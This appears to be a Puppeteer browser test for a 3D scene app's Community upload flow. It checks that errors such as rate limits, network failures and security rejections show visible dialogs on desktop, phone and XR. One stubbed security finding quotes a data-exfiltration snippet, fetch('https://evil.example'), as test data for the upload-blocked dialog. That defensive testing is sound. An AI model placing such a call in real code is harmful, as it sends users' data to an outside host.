// Browser check: a failed Community upload opens a visible gsAlert (desktop,
// a narrow phone width, and the XR dialog the headset paints). The existing
// Upload blocked findings dialog stays the only pop-up for a security rejection.
// A successful publish still ends on the share modal.
//   node browser.mjs
import { spawn } from 'node:child_process';
import { mkdirSync } from 'node:fs';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import puppeteer from 'puppeteer-core';

const dir = dirname(fileURLToPath(import.meta.url));
const repoRoot = join(dir, '../..');
const port = Number(process.env.SIM_PORT || 3647);
const base = `http://127.0.0.1:${port}`;
const shots = process.env.SHOTS || '/opt/cursor/artifacts';
mkdirSync(shots, { recursive: true });

const CODE = "const m = new THREE.Mesh(new THREE.BoxGeometry(0.4,0.4,0.4), new THREE.MeshStandardMaterial({color:0x44aa88})); m.name='uploadErrBox'; m.position.set(0,1.2,-2); scene.add(m);";

let fails = 0, n = 0;
const ok = (name, cond, extra = '') => {
	n++;
	if (!cond) fails++;
	const detail = !cond && extra ? ' — ' + (typeof extra === 'string' ? extra : JSON.stringify(extra)) : '';
	console.log(`${cond ? 'PASS' : 'FAIL'} ${name}${detail}`);
};

const child = spawn(process.execPath, [join(repoRoot, 'test-harness/community-grid/vercel-sim.mjs')], {
	cwd: repoRoot,
	env: { ...process.env, SIM_PORT: String(port), VERCEL: '1', BLOB_READ_WRITE_TOKEN: 'test-token' },
	stdio: ['ignore', 'pipe', 'pipe'],
});
let simLog = '';
await new Promise((resolve, reject) => {
	const timer = setTimeout(() => reject(new Error('vercel-sim did not start\n' + simLog)), 30000);
	const onData = (buf) => {
		simLog += buf.toString();
		if (simLog.includes(`vercel-sim on ${port}`)) { clearTimeout(timer); resolve(); }
	};
	child.stdout.on('data', onData);
	child.stderr.on('data', onData);
	child.on('exit', (code) => {
		if (!simLog.includes(`vercel-sim on ${port}`)) {
			clearTimeout(timer);
			reject(new Error(`vercel-sim exited ${code}\n` + simLog));
		}
	});
});

const browser = await puppeteer.launch({
	executablePath: process.env.CHROME || '/usr/bin/google-chrome',
	headless: 'new',
	args: ['--no-sandbox', '--use-angle=swiftshader', '--enable-unsafe-swiftshader'],
});

async function openPage(viewport) {
	const page = await browser.newPage();
	page._errs = [];
	page.on('pageerror', (e) => page._errs.push(String(e)));
	await page.setViewport(viewport);
	await page.evaluateOnNewDocument(() => {
		const orig = window.fetch.bind(window);
		window.__uploadHits = 0;
		window.fetch = async (url, opts) => {
			const stub = window.__uploadStub;
			const method = (opts && opts.method) || 'GET';
			const path = String(url).split('?')[0];
			const sceneWrite = (method === 'POST' || method === 'PUT') && /\/api\/community-scenes\/?$/.test(path);
			const themeWrite = method === 'POST' && /\/api\/community-themes\/?$/.test(path);
			if (stub && ((stub.themes && themeWrite) || (!stub.themes && sceneWrite))) {
				window.__uploadHits += 1;
				if (stub.network) throw new TypeError(stub.network);
				const headers = { 'Content-Type': stub.type || 'application/json' };
				return new Response(stub.body == null ? '' : stub.body, { status: stub.status || 500, headers });
			}
			return orig(url, opts);
		};
	});
	await page.goto(base + '/', { waitUntil: 'domcontentloaded', timeout: 60000 });
	await page.waitForFunction(() => typeof window.gsSelectTab === 'function', { timeout: 30000 });
	return page;
}

async function shot(page, name) {
	await page.screenshot({ path: join(shots, name) });
}

function dialogState() {
	const alertRoot = document.getElementById('gs-dialog-root');
	const alertCard = document.getElementById('gs-dialog');
	const security = document.getElementById('gs-security-review');
	const publish = document.getElementById('gs-ctx-publish');
	const share = document.getElementById('share-modal');
	const current = window.gsDialogs?.current?.() || null;
	const status = document.getElementById('status');
	const box = alertCard ? alertCard.getBoundingClientRect() : null;
	const okBtn = alertCard?.querySelector('[data-gs-dialog="ok"]');
	const okBox = okBtn ? okBtn.getBoundingClientRect() : null;
	return {
		alertVisible: !!(alertRoot && alertRoot.classList.contains('visible') && !alertRoot.hidden),
		title: document.getElementById('gs-dialog-title')?.textContent || '',
		message: document.getElementById('gs-dialog-message')?.textContent || '',
		mode: current?.mode || '',
		kind: current?.kind || '',
		queued: window.gsDialogs?.queued?.() || 0,
		securityVisible: !!(security && security.classList.contains('visible')),
		securityTitle: security?.querySelector('.gs-modal-title')?.textContent || '',
		securityText: security?.textContent || '',
		publishVisible: !!(publish && publish.classList.contains('visible')),
		publishError: document.getElementById('gs-ctx-publish-error')?.textContent || '',
		publishErrorHidden: document.getElementById('gs-ctx-publish-error')?.hidden !== false,
		shareVisible: !!(share && share.classList.contains('visible')),
		status: status?.textContent || '',
		statusHidden: !!(status && (status.hidden || getComputedStyle(status).display === 'none')),
		hits: window.__uploadHits || 0,
		card: box ? { w: box.width, h: box.height, right: box.right, bottom: box.bottom } : null,
		ok: okBox ? { h: okBox.height, w: okBox.width, bottom: okBox.bottom } : null,
		innerW: window.innerWidth,
		innerH: window.innerHeight,
	};
}

async function waitDialog(page, pred, timeout = 8000) {
	await page.waitForFunction(pred, { timeout });
	return page.evaluate(dialogState);
}

async function openUpload(page) {
	await page.evaluate(() => window.gsSelectTab('community'));
	await page.evaluate(() => document.querySelector('#dchat-community-buttons [data-action="community:upload"]').click());
}

async function dismissAlert(page) {
	await page.evaluate(() => document.querySelector('#gs-dialog [data-gs-dialog="ok"]')?.click());
	await page.waitForFunction(() => {
		const root = document.getElementById('gs-dialog-root');
		return !root || !root.classList.contains('visible');
	}, { timeout: 4000 });
}

try {
	const page = await openPage({ width: 1280, height: 860 });

	await openUpload(page);
	let d = await waitDialog(page, () => {
		const root = document.getElementById('gs-dialog-root');
		return root && root.classList.contains('visible') && /Nothing to upload/.test(document.getElementById('gs-dialog-message')?.textContent || '');
	});
	ok('empty scene shows a dialog instead of only the hidden status', d.alertVisible && d.title === 'Nothing to upload' && /add or load something first/.test(d.message) && d.statusHidden && /Nothing to upload/.test(d.status) && !d.publishVisible, d);
	await shot(page, 'upload-error-empty.png');
	await dismissAlert(page);

	await page.evaluate((code) => window.gsSessionCode.add(code), CODE);
	await page.evaluate(() => { window.__uploadStub = null; window.__uploadHits = 0; });
	await openUpload(page);
	await page.waitForSelector('#gs-ctx-publish.visible', { timeout: 8000 });
	await page.click('#gs-ctx-publish-btn');
	await page.waitForSelector('#share-modal.visible', { timeout: 20000 });
	d = await page.evaluate(dialogState);
	ok('a successful publish still opens the share modal and no error dialog', d.shareVisible && !d.alertVisible && !d.securityVisible, d);
	await shot(page, 'upload-success-share.png');
	await page.evaluate(() => document.getElementById('share-close-btn')?.click());
	await page.waitForFunction(() => !document.getElementById('share-modal')?.classList.contains('visible'), { timeout: 4000 });

	const rateBody = JSON.stringify({
		error: 'Too many uploads from this network. Wait a few minutes and try again.',
		code: 'rate_limited',
	});
	await page.evaluate((body) => { window.__uploadStub = { status: 429, body }; window.__uploadHits = 0; }, rateBody);
	await openUpload(page);
	await page.waitForSelector('#gs-ctx-publish.visible', { timeout: 8000 });
	await page.click('#gs-ctx-publish-btn');
	d = await waitDialog(page, () => /Too many uploads/.test(document.getElementById('gs-dialog-title')?.textContent || ''));
	ok('rate limit dialog names the 8 per 10 minutes limit and the server text', d.alertVisible && d.mode === 'page' && /8 scenes every 10 minutes/.test(d.message) && /Too many uploads from this network/.test(d.message) && /HTTP 429/.test(d.message) && /Upload error:/.test(d.status) && d.hits === 1 && !d.securityVisible, d);
	ok('rate limit OK button is on screen', d.ok && d.ok.h >= 44 && d.card && d.card.right <= d.innerW + 1 && d.ok.bottom <= d.innerH + 1, d);
	await shot(page, 'upload-error-rate-limit.png');
	await dismissAlert(page);

	const unavailable = JSON.stringify({ error: 'Security check unavailable, try later.', code: 'verify_failed' });
	await page.evaluate((body) => { window.__uploadStub = { status: 503, body }; window.__uploadHits = 0; }, unavailable);
	await openUpload(page);
	await page.waitForSelector('#gs-ctx-publish.visible', { timeout: 8000 });
	await page.click('#gs-ctx-publish-btn');
	d = await waitDialog(page, () => document.getElementById('gs-dialog-title')?.textContent === 'Security check unavailable');
	ok('unavailable security check explains why and quotes the server', d.alertVisible && /safety review could not run/.test(d.message) && /Security check unavailable, try later\./.test(d.message) && /HTTP 503/.test(d.message) && /Upload error:/.test(d.status), d);
	await shot(page, 'upload-error-security-unavailable.png');
	await dismissAlert(page);

	const findings = JSON.stringify({
		error: 'This scene was rejected by the security review.',
		code: 'security',
		model: 'pre-scan',
		findings: [{ reason: 'Sends data off the page', lines: '1', snippet: "fetch('https://evil.example')" }],
	});
	await page.evaluate((body) => { window.__uploadStub = { status: 422, body }; window.__uploadHits = 0; }, findings);
	await openUpload(page);
	await page.waitForSelector('#gs-ctx-publish.visible', { timeout: 8000 });
	await page.click('#gs-ctx-publish-btn');
	d = await waitDialog(page, () => {
		const security = document.getElementById('gs-security-review');
		return security && security.classList.contains('visible');
	});
	ok('a security rejection still uses only the Upload blocked dialog', d.securityVisible && d.securityTitle === 'Upload blocked' && /Sends data off the page/.test(d.securityText) && /evil\.example/.test(d.securityText) && !d.alertVisible && d.queued === 0, d);
	await shot(page, 'upload-blocked-findings.png');
	await page.evaluate(() => document.getElementById('gs-security-cancel')?.click());
	await page.waitForFunction(() => {
		const security = document.getElementById('gs-security-review');
		const alert = document.getElementById('gs-dialog-root');
		const securityOpen = security && security.classList.contains('visible');
		const alertOpen = alert && alert.classList.contains('visible');
		return !securityOpen && !alertOpen;
	}, { timeout: 4000 });
	d = await page.evaluate(dialogState);
	ok('dismissing Upload blocked does not reveal a second error dialog', !d.securityVisible && !d.alertVisible && d.queued === 0, d);

	await page.evaluate(() => { window.__uploadStub = { network: 'Failed to fetch' }; window.__uploadHits = 0; });
	await openUpload(page);
	await page.waitForSelector('#gs-ctx-publish.visible', { timeout: 8000 });
	await page.click('#gs-ctx-publish-btn');
	d = await waitDialog(page, () => /Could not reach the server/.test(document.getElementById('gs-dialog-message')?.textContent || ''));
	ok('a network error is visible and includes Failed to fetch', d.alertVisible && d.title === 'Upload failed' && /Failed to fetch/.test(d.message), d);
	await shot(page, 'upload-error-network.png');
	await dismissAlert(page);

	await page.evaluate(() => { window.__uploadStub = { status: 500, body: 'upstream down', type: 'text/plain' }; window.__uploadHits = 0; });
	await openUpload(page);
	await page.waitForSelector('#gs-ctx-publish.visible', { timeout: 8000 });
	await page.click('#gs-ctx-publish-btn');
	d = await waitDialog(page, () => /upstream down/.test(document.getElementById('gs-dialog-message')?.textContent || ''));
	ok('a non-JSON server error shows the body and HTTP status', d.alertVisible && d.message === 'upstream down (HTTP 500)', d);
	await dismissAlert(page);

	await page.evaluate(() => { window.__uploadStub = { status: 400, body: JSON.stringify({ error: 'Invalid scene data: missing codeBlocks array' }) }; });
	await openUpload(page);
	await page.waitForSelector('#gs-ctx-publish.visible', { timeout: 8000 });
	const hitsBefore = await page.evaluate(() => window.__uploadHits);
	await page.evaluate(() => {
		const g = document.getElementById('gs-ctx-publish-genre');
		g.value = 'games';
		g.dispatchEvent(new Event('change', { bubbles: true }));
	});
	await page.click('#gs-ctx-publish-btn');
	await page.waitForFunction(() => /Choose a sub-genre/.test(document.getElementById('gs-ctx-publish-error')?.textContent || ''), { timeout: 4000 });
	d = await page.evaluate(dialogState);
	ok('genre without a sub-genre stays on the publish dialog and does not upload', d.publishVisible && /Choose a sub-genre/.test(d.publishError) && !d.publishErrorHidden && !d.alertVisible && d.hits === hitsBefore, d);
	await shot(page, 'upload-error-genre.png');
	await page.evaluate(() => document.getElementById('gs-ctx-cancel-btn')?.click());
	await page.waitForFunction(() => !document.getElementById('gs-ctx-publish')?.classList.contains('visible'), { timeout: 4000 });
	d = await page.evaluate(dialogState);
	ok('cancel closes the publish dialog without an error pop-up', !d.publishVisible && !d.alertVisible, d);

	await page.evaluate((body) => {
		window.renderer.xr.isPresenting = true;
		window.__uploadStub = { status: 429, body };
		window.__uploadHits = 0;
	}, rateBody);
	await openUpload(page);
	await page.waitForSelector('#gs-ctx-publish.visible', { timeout: 8000 });
	// The XR shell is zero-size on the page, so a coordinate click misses the button.
	await page.evaluate(() => document.getElementById('gs-ctx-publish-btn')?.click());
	d = await waitDialog(page, () => document.getElementById('gs-dialog-title')?.textContent === 'Too many uploads' && window.gsDialogs?.current?.()?.mode === 'xr');
	ok('the same rate-limit dialog is the XR window, not a native alert', d.alertVisible && d.mode === 'xr' && d.kind === 'alert' && /8 scenes every 10 minutes/.test(d.message) && d.card && d.card.w >= 400 && d.card.h > 80, d);
	const xrCard = await page.$('#gs-dialog');
	if (xrCard) await xrCard.screenshot({ path: join(shots, 'upload-error-rate-limit-xr.png') });
	else await shot(page, 'upload-error-rate-limit-xr.png');
	await dismissAlert(page);
	await page.evaluate(() => { window.renderer.xr.isPresenting = false; });

	const errs = page._errs.filter((e) => !/WebGL|swiftshader/i.test(e));
	ok('no page errors on desktop', errs.length === 0, errs.slice(0, 4).join(' | '));
	await page.close();

	const phone = await openPage({ width: 390, height: 844, isMobile: true, hasTouch: true, deviceScaleFactor: 2 });
	await phone.evaluate((code) => window.gsSessionCode.add(code), CODE);
	await phone.evaluate((body) => { window.__uploadStub = { status: 503, body }; }, unavailable);
	await openUpload(phone);
	await phone.waitForSelector('#gs-ctx-publish.visible', { timeout: 8000 });
	await phone.tap('#gs-ctx-publish-btn');
	d = await waitDialog(phone, () => document.getElementById('gs-dialog-title')?.textContent === 'Security check unavailable');
	ok('phone: security-check dialog fits and the OK button is tappable', d.alertVisible && /HTTP 503/.test(d.message) && d.ok && d.ok.h >= 44 && d.card && d.card.right <= d.innerW + 1 && d.ok.bottom <= d.innerH + 1, d);
	await shot(phone, 'upload-error-phone.png');
	await dismissAlert(phone);
	const phoneErrs = phone._errs.filter((e) => !/WebGL|swiftshader/i.test(e));
	ok('no page errors on phone', phoneErrs.length === 0, phoneErrs.slice(0, 4).join(' | '));
	await phone.close();
} finally {
	await browser.close();
	child.kill();
}

console.log(`\n${n - fails}/${n} passed`);
process.exit(fails ? 1 : 0);
